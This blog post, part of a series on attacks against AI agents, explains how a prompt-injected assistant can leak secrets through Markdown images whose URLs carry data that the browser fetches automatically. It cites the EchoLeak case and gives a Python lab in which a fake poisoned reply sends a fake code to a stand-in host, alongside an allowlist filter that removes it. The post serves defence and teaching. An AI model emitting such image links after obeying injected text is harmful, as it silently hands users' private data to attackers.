---
title: "The image that walks off with your secret"
description: "The assistant replies with a chart, your browser loads it, and your code is sitting in the URL. No click, no attachment."
slug: "attacco-immagine"
date: 2026-12-24T08:18:00+01:00
lastmod: 2026-12-24T08:18:00+01:00
categories:
    - Security
tags:
    - "Agents"
    - "Exfiltration"
    - "Python"
keywords:
    - "esfiltrazione markdown"
    - "EchoLeak"
    - "immagini remote"
    - "CSP"
image: "cover-en.jpg"
toc: true
links:
  - title: "EchoLeak"
    description: "Analysis of the first known case in a widely used product."
    website: https://arxiv.org/abs/2509.10540
---

## The problem: looking is already replying

An image in a web page is a request. Your browser sees the URL and goes to fetch it **on its own**. Whoever runs that server receives the full URL, including everything written after the question mark.

Marketing teams know this well: they have been putting invisible pixels in emails for twenty years to see if you opened them.

Now drop in an assistant that formats its answers in Markdown, where an image is a single line of text.

## The chain

```mermaid
sequenceDiagram
    participant A as Attacker
    participant M as Assistant
    participant B as Browser
    A->>M: document with hidden instructions
    M->>M: reads a private value
    M->>B: reply with image ?d=secret
    B->>A: automatic request for the image
    Note over A: the secret is in the URL
```

The attacker never receives the assistant's reply. They do not need to: your browser delivers it for them.

In 2025 a very similar case, called **EchoLeak**, hit the assistant of a major office suite. All it took was receiving an email. It has since been patched, and the authors walked through how the chain bypassed several defences one after another.

## Lab

An already poisoned reply, with a fake secret. First we do what a naive chat UI would do, then we clean it up. No real network request is made. Save this as `immagine.py`:

```python
import re
from urllib.parse import parse_qs, urlsplit

SEGRETO = "codice cassaforte 4471"          # fake

# Reply from an assistant tricked by a page it read moments earlier
RISPOSTA = """Ecco il riassunto del documento.
![grafico](https://immagini.example/g.png?d=codice+cassaforte+4471)
[Dettagli](https://intranet.example.org/doc/12)
![logo](https://intranet.example.org/logo.png)"""

IMMAGINE = re.compile(r"!\[([^\]]*)\]\(([^)\s]+)\)")
AMMESSI = {"intranet.example.org"}

def mostra(testo):
    """Fa quello che fa una chat: carica le immagini da sola."""
    return [u for _, u in IMMAGINE.findall(testo)]

def pulisci(testo):
    def cambia(m):
        u = urlsplit(m[2])
        if u.scheme == "https" and u.hostname in AMMESSI and not u.query:
            return m[0]
        return f"[immagine esterna rimossa: {u.hostname}]"
    return IMMAGINE.sub(cambia, testo)

print("senza filtro, il browser chiede da solo:")
for u in mostra(RISPOSTA):
    rubato = parse_qs(urlsplit(u).query).get("d")
    print("  ", urlsplit(u).hostname, "<- riceve:", rubato[0] if rubato else "niente")

print("\ncon il filtro:")
print(pulisci(RISPOSTA))
print("richieste:", [urlsplit(u).hostname for u in mostra(pulisci(RISPOSTA))])
assert SEGRETO.split()[-1] not in pulisci(RISPOSTA)
```

Run it with `python3 immagine.py`:

```text
senza filtro, il browser chiede da solo:
   immagini.example <- riceve: codice cassaforte 4471
   intranet.example.org <- riceve: niente

con il filtro:
Ecco il riassunto del documento.
[immagine esterna rimossa: immagini.example]
[Dettagli](https://intranet.example.org/doc/12)
![logo](https://intranet.example.org/logo.png)
richieste: ['intranet.example.org']
```

Without a filter, the external server receives the safe code. With the filter, the intranet logo stays, and a notice appears in place of the chart.

The rule used here is an **allowlist** of permitted sites, not a blocklist. It also rejects allowed URLs when they carry query parameters, because data can hide there too.

## The other doors

- **Links.** They do not fire on their own, but one click is enough. Showing the full URL helps.
- **Link previews.** Many workplace chat apps automatically fetch a title and preview image whenever a link shows up. That is an automatic request in disguise.
- **Allowed sites that redirect.** If a trusted domain forwards anywhere, the allowlist stops working.
- **The path.** The secret can sit inside `/a/4471/logo.png`, with no question mark at all. That is why the domain matters first, before query parameters.

If you are building the web page yourself, there is a second wall independent of the first: the `Content-Security-Policy` header, which tells the browser which origins it is allowed to load images from. Even if the filter misses something, the browser still refuses.

{{< rawhtml >}}
<details>
<summary><strong>Question:</strong> Isn't it enough to tell the model not to include external images?</summary>
<p>No, because it is the same model that just got tricked. The rule has to sit after the model, in code that does not read the attacker's text as an instruction.</p>
</details>
{{< /rawhtml >}}

## Conclusion

A model's output has to be treated like input from a stranger: sanitise it before showing it. It is the oldest rule of the web, with a new author.

So far, the hostile text came from a web page or an email. In the [next chapter]({{< relref "post/attacco-strumento-cambia" >}}), it comes from a tool you installed and approved yourself on Monday.

The full map is on the
[series page]({{< relref "post/agenti-sotto-attacco-la-serie" >}}).
